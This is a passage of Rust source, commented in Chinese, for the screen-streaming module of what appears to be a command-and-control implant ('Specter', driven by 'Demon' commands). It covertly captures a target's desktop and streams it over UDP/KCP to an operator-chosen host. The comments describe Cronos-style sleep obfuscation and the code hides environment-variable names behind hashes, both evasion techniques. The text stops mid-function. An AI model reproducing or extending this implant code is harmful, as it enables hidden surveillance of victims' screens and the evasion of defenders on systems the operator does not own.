//! 2590 屏幕流命令与推流节拍（S11）。
//!
//! 分工：
//! - [`crate::screen::stream`] 只把桌面变成 `ScreenFrame`；
//! - 本模块决定「什么时候推、用哪条回调通道发、怎么停」。
//!
//! 推流期间**不走混淆睡眠**。Cronos 系列会在睡眠窗口里 XOR `.rdata`，
//! 而主循环此时仍在调 DXGI / Media Foundation；这些库会读全局字符串和
//! COM 表，读到被打乱的数据会直接崩。实时桌面与长时间混淆睡眠天然互斥，
//! 这里改为普通睡眠。
//!
//! 节拍对齐 rustdesk：
//! - **采集是节拍源**：`AcquireNextFrame` 阻塞到新画面或帧间隔超时，
//!   抓到帧立刻转换、编码、发送；
//! - **只补差额**：一帧处理耗时不足一个帧间隔才补睡 `spf - elapsed`，
//!   处理已经超时就立刻进入下一拍，绝不叠加固定睡眠；
//! - 默认目标 30 fps，可用 `SPECTER_STREAM_TARGET_FPS` 调整（1..=120）；
//! - `SPECTER_STREAM_SLICE_MS` 只覆盖单次采集等待上限（现场 A/B 用），
//!   不再决定帧率。
//!
//! 推流只负责「按时推帧」，不额外拉取任务；停止命令最迟在下一轮
//! `get_job` 被处理，延迟上限等于配置的 sleep 间隔。

use std::time::{Duration, Instant};

use red_cell_common::demon::DemonCommand;
use tracing::{info, warn};

use super::SpecterAgent;

/// 空闲时 KCP 通道的睡眠轮询间隔（毫秒）：无在途数据时降低唤醒频率，
/// 同时保证 ControlWake 在首帧预算（<500ms）内被处理。
const KCP_IDLE_POLL_MS: u64 = 50;

/// 2590 载荷首字节：启动推流。
const SCREEN_ACTION_START: u8 = 1;

/// 2590 载荷首字节：停止推流。
const SCREEN_ACTION_STOP: u8 = 0;

/// 推流目标帧率的默认值，单位 fps。
///
/// 默认 60 fps：硬件编码路径下拖动窗口与视频滚动明显更流畅；若目标机算力或带宽不足，
/// 主循环的「只补差额」节拍与自适应码控会自然降档，亦可由 2590 启动载荷或环境变量切回 30 fps。
const STREAM_TARGET_FPS_DEFAULT: u32 = 60;

/// 异步硬件编码器尚未就绪（`needs_input == false` 且本拍无输出）时的短轮询间隔，单位毫秒。
///
/// 避免编码器只差几毫秒就吐出上一帧时主循环白睡满一整拍（16.7 / 33.3 ms）。
/// 本机 RX 580 实测 3 ms 相比 2 ms：零拷贝 1080p60 编码帧率保持约 59.8 fps，
/// 忙等 `pump` 调用从约 287 次/秒降到约 181 次/秒；CPU 回读兜底约 59.6 fps。
const ENCODER_BUSY_POLL_INTERVAL: Duration = Duration::from_millis(3);

/// 2590 启动载荷中可选目标帧率字段之前的固定头长度（action + port + host_len）。
const SCREEN_START_HEADER_LEN: usize = 4;

/// 2590 启动载荷分辨率档位编码：原画（不缩放）。
const SCREEN_RESOLUTION_CODE_NATIVE: u8 = 0;

/// 2590 启动载荷分辨率档位编码：1080p 上限。
const SCREEN_RESOLUTION_CODE_1080P: u8 = 1;

/// 2590 启动载荷分辨率档位编码：720p 上限。
const SCREEN_RESOLUTION_CODE_720P: u8 = 2;

/// 1080p 分辨率档位对应的最大输出高度，单位像素。
const SCREEN_MAX_HEIGHT_1080P: u32 = 1080;

/// 720p 分辨率档位对应的最大输出高度，单位像素。
const SCREEN_MAX_HEIGHT_720P: u32 = 720;

/// 独立屏幕推流线程名，便于调试器与日志辨认。
#[cfg(windows)]
const SCREEN_WORKER_THREAD_NAME: &str = "specter-screen";

/// 目标帧率下限，单位 fps。
///
/// 1 fps 是「几乎静止也保持一张活帧」的最低值，低于它不如直接停流。
const STREAM_TARGET_FPS_MIN: u32 = 1;

/// 目标帧率上限，单位 fps。
///
/// 与 rustdesk 的上限对齐；采集等待上限 100 ms 也能覆盖 120 fps
/// （8.3 ms/帧）的节拍。
const STREAM_TARGET_FPS_MAX: u32 = 120;

/// 单次采集等待上限，单位毫秒。
///
/// 等待本身就是节拍源，但必须设上界：停流、背压和 NACK 都要在百毫秒级
/// 得到响应。与 `screen::stream::MAX_ACQUIRE_WAIT_MS` 保持一致。
const STREAM_ACQUIRE_WAIT_MS_MAX: u32 = 100;

/// 读取推流目标帧率。
///
/// 环境变量 `SPECTER_STREAM_TARGET_FPS` 用于现场调档；缺省、非法或越界
/// 一律回退到 [`STREAM_TARGET_FPS_DEFAULT`]。
fn target_fps() -> u32 {
    const H_ENV: u64 = crate::strhash::fnv1a64(b"SPECTER_STREAM_TARGET_FPS");
    let raw = crate::strhash::env_var_hashed(H_ENV).and_then(|v| v.into_string().ok());
    parse_target_fps(raw.as_deref())
}

/// 解析目标帧率文本；抽出来便于单测，不依赖进程环境变量。
fn parse_target_fps(raw: Option<&str>) -> u32 {
    raw.and_then(|value| value.trim().parse::<u32>().ok())
        .filter(|value| (STREAM_TARGET_FPS_MIN..=STREAM_TARGET_FPS_MAX).contains(value))
        .unwrap_or(STREAM_TARGET_FPS_DEFAULT)
}

/// 由目标帧率算出帧间隔。
///
/// 用微秒而不是毫秒：30 fps 的真实间隔是 33.333 ms，按 33 ms 会跑成
/// 30.3 fps，长时间推流会持续偏快；微秒精度还能覆盖 60/120 fps。
fn frame_interval(fps: u32) -> Duration {
    let clamped = fps.clamp(STREAM_TARGET_FPS_MIN, STREAM_TARGET_FPS_MAX);
    Duration::from_micros(1_000_000 / u64::from(clamped))
}

/// 读取单次采集等待上限，单位毫秒。
///
/// 缺省值取一个帧间隔（30 fps → 33 ms），让采集阻塞等满一拍；环境变量
/// `SPECTER_STREAM_SLICE_MS` 可覆盖，用于现场 A/B 和压测。调用方传入已算好
/// 的帧间隔，避免在这里重复解析目标帧率。
fn stream_acquire_wait_ms(interval: Duration) -> u32 {
    // 毫秒向下取整：30 fps 的 33.333 ms 取 33 ms，宁可短等一次，也不要让
    // 采集等待超过帧间隔把节拍拖慢。
    let default_ms = interval.as_millis().clamp(1, u128::from(STREAM_ACQUIRE_WAIT_MS_MAX)) as u32;
    const H_ENV: u64 = crate::strhash::fnv1a64(b"SPECTER_STREAM_SLICE_MS");
    let raw = crate::strhash::env_var_hashed(H_ENV).and_then(|v| v.into_string().ok());
    parse_acquire_wait_ms(raw.as_deref(), default_ms)
}

/// 解析采集等待覆盖值；非法、0 或超过上限一律用调用方给的缺省值。
fn parse_acquire_wait_ms(raw: Option<&str>, default_ms: u32) -> u32 {
    raw.and_then(|value| value.trim().parse::<u32>().ok())
        .filter(|value| (1..=STREAM_ACQUIRE_WAIT_MS_MAX).contains(value))
        .unwrap_or(default_ms)
}

/// 连续失败多少次后自动停流。
///
/// 按默认 60 fps 计算约 1 秒；到这个量级仍无恢复就停：继续重试只会刷
/// 日志、烧 CPU。
const MAX_CONSECUTIVE_SCREEN_FAILURES: u32 = 60;

/// 推流期间请求的高精度定时器周期，单位毫秒。
///
/// Windows 默认定时器粒度约 15.6 ms，会让「补睡到下一拍」多睡 6~7 ms，
/// 30 fps 实际只能跑到 24 fps。推流时把粒度压到 1 ms，停流后立即恢复。
#[cfg(windows)]
const STREAM_TIMER_PERIOD_MS: u32 = 1;

/// `timeBeginPeriod` 的成功返回码（WinMM 的 TIMERR_NOERROR）。
#[cfg(windows)]
const TIMERR_NOERROR: u32 = 0;

/// 停流后保留屏幕管线（DXGI/MF）的热身时长。
///
/// 页面关闭后立即可再次打开；保留 30 秒管线可省去约 250 ms 的采集/编码器
/// 初始化，同时不抓帧、不编码、不发视频包。超时自动释放全部 COM/GPU 资源。
#[cfg(windows)]
const SCREEN_WORKER_WARM_HOLD: Duration = Duration::from_secs(30);

/// 保温暂停态的 UDP 轮询间隔：只维持保活/KCP，不触发采集与编码。
#[cfg(windows)]
const SCREEN_WORKER_IDLE_POLL: Duration = Duration::from_millis(50);

/// 2590 载荷解析后的动作。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ScreenAction {
    /// 启动推流。
    Start,
    /// 停止推流。
    Stop,
    /// 首字节缺失或不认识，整包忽略。
    Ignore,
}

/// 只读载荷首字节判断动作，其余字节携带可选 UDP 端点与目标帧率。
fn parse_screen_action(payload: &[u8]) -> ScreenAction {
    match payload.first().copied() {
        Some(SCREEN_ACTION_START) => ScreenAction::Start,
        Some(SCREEN_ACTION_STOP) => ScreenAction::Stop,
        _ => ScreenAction::Ignore,
    }
}

/// 从 2590 启动载荷尾部解析可选的目标帧率（1..=120 fps）。
///
/// 布局：`[0]=1 [1..3]=port_be [3]=host_len [4..4+host_len]=host_utf8 [4+host_len]=target_fps [4+host_len+1]=res_code`。
/// 老版本 master 不带该字节，返回 `None` 后沿用环境变量或默认 60 fps。
fn parse_screen_target_fps(payload: &[u8]) -> Option<u32> {
    if payload.first().copied() != Some(SCREEN_ACTION_START) {
        return None;
    }
    if payload.len() <= SCREEN_START_HEADER_LEN {
        return None;
    }
    let host_len = usize::from(payload[3]);
    let fps_offset = SCREEN_START_HEADER_LEN.checked_add(host_len)?;
    let raw = u32::from(*payload.get(fps_offset)?);
    (STREAM_TARGET_FPS_MIN..=STREAM_TARGET_FPS_MAX).contains(&raw).then_some(raw)
}

/// 从 2590 启动载荷尾部解析可选的最大输出高度档位。
///
/// 返回 `Some(None)` 表示显式切回原画，`Some(Some(1080))` / `Some(Some(720))` 表示
/// 压低到对应高度，`None` 表示载荷未携带该字段（沿用当前值或默认原画）。
fn parse_screen_max_height(payload: &[u8]) -> Option<Option<u32>> {
    if payload.first().copied() != Some(SCREEN_ACTION_START) {
        return None;
    }
    if payload.len() <= SCREEN_START_HEADER_LEN {
        return None;
    }
    let host_len = usize::from(payload[3]);
    let res_offset = SCREEN_START_HEADER_LEN.checked_add(host_len)?.checked_add(1)?;
    match *payload.get(res_offset)? {
        SCREEN_RESOLUTION_CODE_NATIVE => Some(None),
        SCREEN_RESOLUTION_CODE_1080P => Some(Some(SCREEN_MAX_HEIGHT_1080P)),
        SCREEN_RESOLUTION_CODE_720P => Some(Some(SCREEN_MAX_HEIGHT_720P)),
        _ => None,
    }
}

/// 从 2590 启动载荷尾部解析可选的显示器下标（0=主屏，1..15=副屏）。
///
/// 布局：`...[4+host_len]=fps [4+host_len+1]=res_code [4+host_len+2]=monitor_index`。
/// 老版本 master 不带该字节，返回 `None` 后沿用当前值或默认主屏 0。
fn parse_screen_monitor_index(payload: &[u8]) -> Option<u8> {
    const MAX_MONITOR_INDEX: u8 = 15;
    if payload.first().copied() != Some(SCREEN_ACTION_START) {
        return None;
    }
    if payload.len() <= SCREEN_START_HEADER_LEN {
        return None;
    }
    let host_len = usize::from(payload[3]);
    let mon_offset = SCREEN_START_HEADER_LEN.checked_add(host_len)?.checked_add(2)?;
    let raw = *payload.get(mon_offset)?;
    (raw <= MAX_MONITOR_INDEX).then_some(raw)
}

/// 推流开始时请求 1 ms 系统定时器粒度。
///
/// 只调整当前进程的计时精度；系统不支持时返回非 0，推流仍可继续，
/// 只是帧率会回落到约 24 fps，不能因此中断画面。
#[cfg(windows)]
#[allow(unsafe_code)]
fn enable_high_resolution_timer() {
    // SAFETY: `timeBeginPeriod` 只接收一个整数周期，不持有指针，
    // 也不要求调用方维护任何资源；返回值按 WinMM 约定检查即可。
    let result = unsafe { windows::Win32::Media::timeBeginPeriod(STREAM_TIMER_PERIOD_MS) };
    if result == TIMERR_NOERROR {
        info!(period_ms = STREAM_TIMER_PERIOD_MS, "屏幕流已启用高精度定时器");
    } else {
        warn!(code = result, "屏幕流启用高精度定时器失败，帧率可能偏低");
    }
}

/// 推流结束时恢复系统默认定时器粒度。
#[cfg(windows)]
#[allow(unsafe_code)]
fn disable_high_resolution_timer() {
    // SAFETY: 与 `enable_high_resolution_timer` 成对调用，参数为同一整数周期。
    let result = unsafe { windows::Win32::Media::timeEndPeriod(STREAM_TIMER_PERIOD_MS) };
    if result != TIMERR_NOERROR {
        warn!(code = result, "屏幕流恢复默认定时器粒度失败");
    }
}

#[cfg(windows)]
use std::sync::{
    Arc, Mutex,
    atomic::{AtomicBool, Ordering},
    mpsc as std_mpsc,
};

#[cfg(windows)]
use red_cell_common::transport::kcp::KcpSession;

#[cfg(windows)]
use crate::bof_transport::SendOutcome;
#[cfg(windows)]
use crate::screen::ScreenStreamer;

/// 发送给独立屏幕推流线程的控制指令。
#[cfg(windows)]
enum ScreenWorkerCommand {
    /// 运行中热切换目标帧率（1..=120 fps）。
    SetFps(u32),
    /// 运行中热切换最大输出高度（`None`=原画，`Some(1080)`/`Some(720)`）。
    SetMaxHeight(Option<u32>),
    /// 运行中热切换采集的目标显示器（0=主屏，1..N=副屏）。
    SetMonitor(u8),
    /// 主循环刚向共享 KCP 会话写入了回调包，立刻唤醒线程把 UDP 数据报冲刷出去。
    FlushKcp,
    /// 暂停推流但保留 DXGI/MF 管线，进入最多 30 秒保温态。
    Suspend,
    /// 从保温态恢复推流，清空旧参考链并立刻补 IDR。
    Resume,
    /// 优雅停止推流并释放 DXGI/MF 与 UDP 套接字。
    Stop,
}

/// 独立屏幕推流线程的生命周期句柄。
///
/// 主循环通过本句柄控制推流参数、共享 KCP 会话并在停流或退出时回收线程，
/// 全程不把 DXGI/MF 对象暴露到主线程。
#[cfg(windows)]
pub(super) struct ScreenWorkerHandle {
    /// 向推流线程下发控制与 KCP 冲刷指令的通道。
    cmd_tx: std_mpsc::Sender<ScreenWorkerCommand>,
    /// 与推流线程共享的 KCP 会话（供 BOF 与文件下载通道零拷贝复用）。
    kcp: Option<Arc<Mutex<KcpSession>>>,
    /// 推流线程存活标记；线程退出（正常或连续失败）时自动清零。
    alive: Arc<AtomicBool>,
    /// 最近一次下发给线程的目标帧率，用于重复命令去重。
    target_fps: u32,
    /// 最近一次下发给线程的最大输出高度，用于重复命令去重。
    max_output_height: Option<u32>,
    /// 最近一次下发给线程的显示器下标，用于重复命令去重。
    monitor_index: u8,
    /// 当前是否处于停流保温态（尚未真正退出线程）。
    suspended: bool,
    /// 操作系统线程句柄；停流或 `Drop` 时 join 回收，避免 COM 资源悬挂。
    join: Option<std::thread::JoinHandle<()>>,
}

#[cfg(windows)]
impl std::fmt::Debug for ScreenWorkerHandle {
    fn fmt(&self, formatter: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        formatter
            .debug_struct("ScreenWorkerHandle")
            .field("alive", &self.is_alive())
            .field("target_fps", &self.target_fps)
            .field("max_output_height", &self.max_output_height)
            .field("has_kcp", &self.kcp.is_some())
            .field("suspended", &self.suspended)
            .finish_non_exhaustive()
    }
}

#[cfg(windows)]
impl ScreenWorkerHandle {
    /// 独立推流线程是否仍在运行。
    pub(super) fn is_alive(&self) -> bool {
        self.alive.load(Ordering::Acquire)
    }

    /// 取共享 KCP 会话句柄，供 BOF 线程使用。
    pub(super) fn kcp_session(&self) -> Option<Arc<Mutex<KcpSession>>> {
        if !self.is_alive() {
            return None;
        }
        self.kcp.as_ref().filter(|slot| slot.lock().is_ok()).map(Arc::clone)
    }

    /// 通过共享 KCP 会话发送一条回调消息，并立刻唤醒推流线程冲刷 UDP。
    pub(super) fn send_kcp_channel(
        &self,
        channel: u32,
        request_id: u32,
        payload: &[u8],
    ) -> SendOutcome {
        if !self.is_alive() {
            return SendOutcome::NoSession;
        }
        let Some(slot) = self.kcp.as_ref() else {
            return SendOutcome::NoSession;
        };
        let outcome = crate::bof_transport::send_on_session_with_request_id(
            slot,
            channel,
            Some(request_id),
            payload,
        );
        if matches!(&outcome, SendOutcome::Accepted(_)) {
            let _ = self.cmd_tx.send(ScreenWorkerCommand::FlushKcp);
        }
        outcome
    }

    /// 推流线程是否处于保温暂停态。
    fn is_suspended(&self) -> bool {
        self.suspended
    }

    /// 停流但不立即销毁 DXGI/MF 管线（进入 30 秒保温态）。
    fn suspend(&mut self) {
        if !self.suspended {
            let _ = self.cmd_tx.send(ScreenWorkerCommand::Suspend);
            self.suspended = true;
        }
    }

    /// 从保温态恢复推流。
    fn resume(&mut self) {
        if self.suspended {
            let _ = self.cmd_tx.send(ScreenWorkerCommand::Resume);
            self.suspended = false;
        }
    }

    /// 热切换推流线程的目标帧率。
    fn set_target_fps(&mut self, fps: u32) {
        if self.target_fps == fps {
            return;
        }
        self.target_fps = fps;
        let _ = self.cmd_tx.send(ScreenWorkerCommand::SetFps(fps));
    }

    /// 热切换推流线程的最大输出高度。
    fn set_max_output_height(&mut self, max_height: Option<u32>) {
        if self.max_output_height == max_height {
            return;
        }
        self.max_output_height = max_height;
        let _ = self.cmd_tx.send(ScreenWorkerCommand::SetMaxHeight(max_height));
    }

    /// 热切换推流线程的目标显示器下标。
    fn set_monitor_index(&mut self, monitor_index: u8) {
        if self.monitor_index == monitor_index {
            return;
        }
        self.monitor_index = monitor_index;
        let _ = self.cmd_tx.send(ScreenWorkerCommand::SetMonitor(monitor_index));
    }

    /// 通知推流线程退出并同步等待其释放资源。
    fn stop(mut self) {
        self.shutdown_inner();
    }

    /// `stop` 与 `Drop` 共用的退出收尾逻辑。
    fn shutdown_inner(&mut self) {
        let _ = self.cmd_tx.send(ScreenWorkerCommand::Stop);
        if let Some(handle) = self.join.take() {
            let _ = handle.join();
        }
    }
}

#[cfg(windows)]
impl Drop for ScreenWorkerHandle {
    fn drop(&mut self) {
        self.shutdown_inner();
    }
}

/// 推流线程的 COM 多线程套间守卫：确保 DXGI/MF/WinRT 在专用线程上配对初始化与反初始化。
#[cfg(windows)]
struct ComThreadGuard {
    /// 是否由本守卫成功初始化了 COM（仅 S_OK / S_FALSE 时需要在 Drop 配对 CoUninitialize）。
    initialized: bool,
}

#[cfg(windows)]
#[allow(unsafe_code)]
impl ComThreadGuard {
    fn enter() -> Self {
        use windows::Win32::Foundation::{S_FALSE, S_OK};
        use windows::Win32::System::Com::{COINIT_MULTITHREADED, CoInitializeEx};
        // SAFETY: 在新建的独立线程入口初始化 MTA COM 套间，不传递外部指针。
        let hr = unsafe { CoInitializeEx(None, COINIT_MULTITHREADED) };
        Self { initialized: hr == S_OK || hr == S_FALSE }
    }
}

#[cfg(windows)]
#[allow(unsafe_code)]
impl Drop for ComThreadGuard {
    fn drop(&mut self) {
        if self.initialized {
            // SAFETY: 与 `ComThreadGuard::enter` 在同一线程上配对调用，且在所有 COM 对象销毁之后执行。
            unsafe { windows::Win32::System::Com::CoUninitialize() };
        }
    }
}

/// 推流线程的高精度定时器 RAII 守卫，保证任何退出路径都会恢复系统默认粒度。
#[cfg(windows)]
struct HighResTimerGuard;

#[cfg(windows)]
impl HighResTimerGuard {
    fn enter() -> Self {
        enable_high_resolution_timer();
        Self
    }
}

#[cfg(windows)]
impl Drop for HighResTimerGuard {
    fn drop(&mut self) {
        disable_high_resolution_timer();
    }
}

/// 推流线程存活标记 RAII 守卫：无论正常退出还是 panic 都会将 `alive` 清零。
#[cfg(windows)]
struct AliveGuard(Arc<AtomicBool>);

#[cfg(windows)]
impl Drop for AliveGuard {
    fn drop(&mut self) {
        self.0.store(false, Ordering::Release);
    }
}

/// 启动独立的屏幕推流 OS 线程，独占 DXGI/MF 采集编码与 UDP 收发循环。
#[cfg(windows)]
fn spawn_screen_worker(
    request_id: u32,
    initial_fps: u32,
    initial_max_height: Option<u32>,
    initial_monitor_index: u8,
    udp: super::screen_udp::ScreenUdpTransport,
) -> std::io::Result<ScreenWorkerHandle> {
    let kcp = udp.kcp_session();
    let alive = Arc::new(AtomicBool::new(true));
    let worker_alive = Arc::clone(&alive);
    let (cmd_tx, cmd_rx) = std_mpsc::channel();

    let join = std::thread::Builder::new().name(SCREEN_WORKER_THREAD_NAME.to_string()).spawn(
        move || {
            run_screen_worker_thread(
                request_id,
                initial_fps,
                initial_max_height,
                initial_monitor_index,
                udp,
                cmd_rx,
                worker_alive,
            );
        },
    )?;

    Ok(ScreenWorkerHandle {
        cmd_tx,
        kcp,
        alive,
        target_fps: initial_fps,
        max_output_height: initial_max_height,
        monitor_index: initial_monitor_index,
        suspended: false,
        join: Some(join),
    })
}

/// 独立推流线程主循环：脱离 HTTP 心跳与命令派发，恒定按目标帧率推流。
#[cfg(windows)]
fn run_screen_worker_thread(
    request_id: u32,
    mut current_fps: u32,
    initial_max_height: Option<u32>,
    initial_monitor_index: u8,
    mut udp: super::screen_udp::ScreenUdpTransport,
    cmd_rx: std_mpsc::Receiver<ScreenWorkerCommand>,
    alive: Arc<AtomicBool>,
) {
    // 声明顺序决定逆序 Drop：COM 守卫最先声明、最后释放，确保所有 DXGI/MF 对象先于 CoUninitialize 销毁。
    let _com_guard = ComThreadGuard::enter();
    let _alive_guard = AliveGuard(alive);
    let _timer_guard = HighResTimerGuard::enter();

    let mut streamer = match ScreenStreamer::new_with_monitor(
        current_fps,
        initial_max_height,
        initial_monitor_index,
    ) {
        Ok(streamer) => streamer,
        Err(error) => {
            warn!(request_id, %error, "屏幕流独立线程启动失败（采集器/编码器不可用）");
            return;
        }
    };

    // 推流建链后立即上报当前显示器总数与活动屏下标，供前端顶栏展示切屏按钮。
    let _ = udp.send_kcp_channel(
        super::kcp_channels::KCP_CHAN_RTT_PROBE,
        0,
        &[streamer.monitor_count(), streamer.monitor_index()],
    );

    let mut interval = frame_interval(current_fps);
    let mut acquire_wait_ms = stream_acquire_wait_ms(interval);
    streamer.set_target_interval(interval);

    info!(
        request_id,
        width = streamer.width(),
        height = streamer.height(),
        target_fps = current_fps,
        max_output_height = ?initial_max_height,
        hardware = streamer.is_hardware(),
        encoder = streamer.encoder_name(),
        bitrate_bps = streamer.bitrate_bps(),
        "屏幕流独立推流线程已启动（UDP）"
    );

    let mut error_streak: u32 = 0;
    let mut next_tick = Instant::now();
    let mut suspended = false;

    'worker: loop {
        if suspended {
            let hold_until = Instant::now() + SCREEN_WORKER_WARM_HOLD;
            info!(
                request_id,
                hold_secs = SCREEN_WORKER_WARM_HOLD.as_secs(),
                "屏幕流进入保温暂停态（不抓帧不编码，保留 DXGI/MF 管线）"
            );
            let mut resumed = false;
            loop {
                let remaining = hold_until.saturating_duration_since(Instant::now());
                if remaining.is_zero() {
                    break;
                }
                match cmd_rx.recv_timeout(remaining.min(SCREEN_WORKER_IDLE_POLL)) {
                    Ok(ScreenWorkerCommand::Stop)
                    | Err(std_mpsc::RecvTimeoutError::Disconnected) => {
                        break 'worker;
                    }
                    Ok(ScreenWorkerCommand::Resume) => {
                        suspended = false;
                        resumed = true;
                        match streamer.reset_after_idle() {
                            Ok(()) => {
                                let _ = udp.take_keyframe_request();
                                next_tick = Instant::now();
                                info!(request_id, "屏幕流从保温态恢复推流");
                            }
                            Err(error) => {
                                warn!(request_id, %error, "保温恢复重建转换器/编码器失败，继续尝试推流");
                                let _ = udp.take_keyframe_request();
                                next_tick = Instant::now();
                            }
                        }
                        break;
                    }
                    Ok(ScreenWorkerCommand::FlushKcp) => {
                        udp.flush_kcp_now();
                    }
                    Ok(ScreenWorkerCommand::SetFps(new_fps)) => {
                        if current_fps != new_fps && streamer.set_target_fps(new_fps).is_ok() {
                            current_fps = new_fps;
                            interval = frame_interval(current_fps);
                            acquire_wait_ms = stream_acquire_wait_ms(interval);
                            streamer.set_target_interval(interval);
                            info!(request_id, target_fps = current_fps, "保温态中已热切换目标帧率");
                        }
                    }
                    Ok(ScreenWorkerCommand::SetMaxHeight(new_max_height)) => {
                        if streamer.max_output_height() != new_max_height
                            && streamer.set_max_output_height(new_max_height).is_ok()
                        {
                            info!(
                                request_id,
                                max_output_height = ?new_max_height,
                                width = streamer.width(),
                                height = streamer.height(),
                                "保温态中已热切换分辨率档位"
                            );
                        }
                    }
                    Ok(ScreenWorkerCommand::SetMonitor(new_monitor)) => {
                        if streamer.monitor_index() != new_monitor
                            && streamer.set_monitor_index(new_monitor).is_ok()
                        {
                            info!(
                                request_id,
                                monitor_index = streamer.monitor_index(),
                                monitor_count = streamer.monitor_count(),
                                width = streamer.width(),
                                height = streamer.height(),
                                "保温态中已热切换显示器"
                            );
                        }
                    }
                    Ok(ScreenWorkerCommand::Suspend) => {}
                    Err(std_mpsc::RecvTimeoutError::Timeout) => {}
                }
                udp.pump();
                let _ = udp.take_keyframe_request();
            }
            if resumed {
                continue 'worker;
            }
            info!(request_id, "屏幕流保温超时，释放采集与编码管线");
            break 'worker;
        }

        // 每拍开始前先非阻塞排空控制指令，保证 Stop / 参数切换即时生效。
        loop {
            match cmd_rx.try_recv() {
                Ok(ScreenWorkerCommand::Stop) | Err(std_mpsc::TryRecvError::Disconnected) => {
                    break 'worker;
                }
                Ok(ScreenWorkerCommand::Suspend) => {
                    suspended = true;
                    break;
                }
                Ok(ScreenWorkerCommand::Resume) => {}
                Ok(ScreenWorkerCommand::FlushKcp) => {
                    udp.flush_kcp_now();
                }
                Ok(ScreenWorkerCommand::SetFps(new_fps)) => {
                    if current_fps != new_fps {
                        match streamer.set_target_fps(new_fps) {
                            Ok(()) => {
                                current_fps = new_fps;
                                interval = frame_interval(current_fps);
                                acquire_wait_ms = stream_acquire_wait_ms(interval);
                                streamer.set_target_interval(interval);
                                next_tick = Instant::now();
                                info!(
                                    request_id,
                                    target_fps = current_fps,
                                    "屏幕流独立线程已热切换目标帧率"
                                );
                            }
                            Err(error) => {
                                warn!(
                                    request_id,
                                    target_fps = new_fps,
                                    %error,
                                    "屏幕流独立线程热切换目标帧率失败"
                                );
                            }
                        }
                    }
                }
                Ok(ScreenWorkerCommand::SetMaxHeight(new_max_height)) => {
                    if streamer.max_output_height() != new_max_height {
                        match streamer.set_max_output_height(new_max_height) {
                            Ok(()) => {
                                info!(
                                    request_id,
                                    max_output_height = ?new_max_height,
                                    width = streamer.width(),
                                    height = streamer.height(),
                                    "屏幕流独立线程已热切换分辨率档位"
                                );
                            }
                            Err(error) => {
                                warn!(
                                    request_id,
                                    max_output_height = ?new_max_height,
                                    %error,
                                    "屏幕流独立线程热切换分辨率档位失败"
                                );
                            }
                        }
                    }
                }
                Ok(ScreenWorkerCommand::SetMonitor(new_monitor)) => {
                    if streamer.monitor_index() != new_monitor {
                        match streamer.set_monitor_index(new_monitor) {
                            Ok(()) => {
                                let _ = udp.send_kcp_channel(
                                    super::kcp_channels::KCP_CHAN_RTT_PROBE,
                                    0,
                                    &[streamer.monitor_count(), streamer.monitor_index()],
                                );
                                info!(
                                    request_id,
                                    monitor_index = streamer.monitor_index(),
                                    monitor_count = streamer.monitor_count(),
                                    width = streamer.width(),
                                    height = streamer.height(),
                                    "屏幕流独立线程已热切换显示器"
                                );
                            }
                            Err(error) => {
                                warn!(
                                    request_id,
                                    monitor_index = new_monitor,
                                    %error,
                                    "屏幕流独立线程热切换显示器失败"
                                );
                            }
                        }
                    }
                }
                Err(std_mpsc::TryRecvError::Empty) => break,
            }
        }

        if suspended {
            continue 'worker;
        }

        // 无条件推进 UDP 收发（NACK / 保活 / IDR / KCP）。
        udp.pump();
        let keyframe_requested = udp.take_keyframe_request();
        let send_failures = Some(udp.send_failures());

        streamer.note_transport_pressure(send_failures);
        if keyframe_requested {
            if streamer.force_keyframe() {
                info!("收到对端关键帧请求，已通知编码器生成 IDR");
            } else {
                warn!("收到对端关键帧请求，但被编码器节流拦下，下一拍重试");
            }
        }

        let pump_start = Instant::now();
        let pump_result = streamer.pump(acquire_wait_ms);
        streamer.record_pump_elapsed(pump_start.elapsed());

        let emitted_any = match pump_result {
            Ok(frames) => {
                error_streak = 0;
                let any = !frames.is_empty();
                for frame in frames {
                    let is_idr = frame.flags.is_keyframe();
                    let encoder_hardware = frame.flags.is_hardware_encoder();
                    let send_start = Instant::now();
                    if !udp.send_video_frame(&frame.payload, is_idr, encoder_hardware) {
                        warn!(
                            frame_seq = frame.frame_seq,
                            bytes = frame.payload.len(),
                            "屏幕 UDP 帧入队失败，丢弃该帧"
                        );
                    }
                    streamer.record_send_elapsed(send_start.elapsed());
                }
                any
            }
            Err(error) => {
                if !error.is_recoverable_capture_session() {
                    error_streak = error_streak.saturating_add(1);
                    if error_streak >= MAX_CONSECUTIVE_SCREEN_FAILURES {
                        warn!(
                            request_id,
                            %error,
                            failures = error_streak,
                            "屏幕流独立线程连续失败，自动停止推流"
                        );
                        break 'worker;
                    }
                    warn!(%error, failures = error_streak, "屏幕流独立线程本拍失败，下一拍重试");
                }
                false
            }
        };

        let after_pump = Instant::now();
        let encoder_busy = !streamer.needs_input();
        let sleep_for = if !emitted_any && encoder_busy {
            // 短轮询等待 NeedInput，但保留 next_tick 相位：若每次忙等都把
            // next_tick 重置到当前时刻，CPU 回读兜底会积累 ~0.4 ms/帧的相位漂移。
            ENCODER_BUSY_POLL_INTERVAL
        } else {
            next_tick += interval;
            if next_tick < after_pump {
                next_tick = after_pump;
            }
            next_tick.saturating_duration_since(after_pump)
        };

        if !sleep_for.is_zero() {
            let sleep_start = Instant::now();
            let wake_at = sleep_start + sleep_for;
            while let Some(remaining) = wake_at.checked_duration_since(Instant::now()) {
                match cmd_rx.recv_timeout(remaining) {
                    Ok(ScreenWorkerCommand::Stop)
                    | Err(std_mpsc::RecvTimeoutError::Disconnected) => break 'worker,
                    Ok(ScreenWorkerCommand::Suspend) => {
                        suspended = true;
                        break;
                    }
                    Ok(ScreenWorkerCommand::Resume) => {}
                    Ok(ScreenWorkerCommand::FlushKcp) => {
                        // 立刻冲刷 KCP 后继续睡满本拍剩余时间，不打乱视频帧节拍。
                        udp.flush_kcp_now();
                    }
                    Ok(ScreenWorkerCommand::SetFps(new_fps)) => {
                        if current_fps != new_fps && streamer.set_target_fps(new_fps).is_ok() {
                            current_fps = new_fps;
                            interval = frame_interval(current_fps);
                            acquire_wait_ms = stream_acquire_wait_ms(interval);
                            streamer.set_target_interval(interval);
                            next_tick = Instant::now();
                            info!(
                                request_id,
                                target_fps = current_fps,
                                "屏幕流独立线程已热切换目标帧率"
                            );
                        }
                        break;
                    }
                    Ok(ScreenWorkerCommand::SetMaxHeight(new_max_height)) => {
                        if streamer.max_output_height() != new_max_height
                            && streamer.set_max_output_height(new_max_height).is_ok()
                        {
                            info!(
                                request_id,
                                max_output_height = ?new_max_height,
                                width = streamer.width(),
